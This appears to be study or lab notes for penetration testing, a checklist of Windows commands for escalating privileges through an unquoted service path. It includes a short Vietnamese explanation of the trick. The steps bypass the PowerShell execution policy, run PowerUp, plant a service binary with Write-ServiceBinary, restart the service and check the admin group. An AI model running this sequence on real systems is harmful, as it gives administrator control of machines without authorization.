 - [ ] `whoami /priv`
      SeShutdownPrivilege           Shut down the system                 Disabled
C:\Program Files\Enterprise Apps\Current.exe 
C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe 
Để tên file trùng tên folder khiến cho win đọc và chạy nhầm
- [ ] `powershell -ep bypass`
- [ ] `. .\PowerUp.ps1`
- [ ] `Invoke-AllChecks`
- [ ] `Get-UnquotedService`
- [ ] `icacls "C:\"`
- [ ] `icacls "C:\Program Files"`
- [ ] `icacls "C:\Program Files\Enterprise Apps"`
- [ ] `Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"`
- [ ] `Restart-Service GammaService`
- [ ] `net user`
- [ ] `net localgroup administrators`
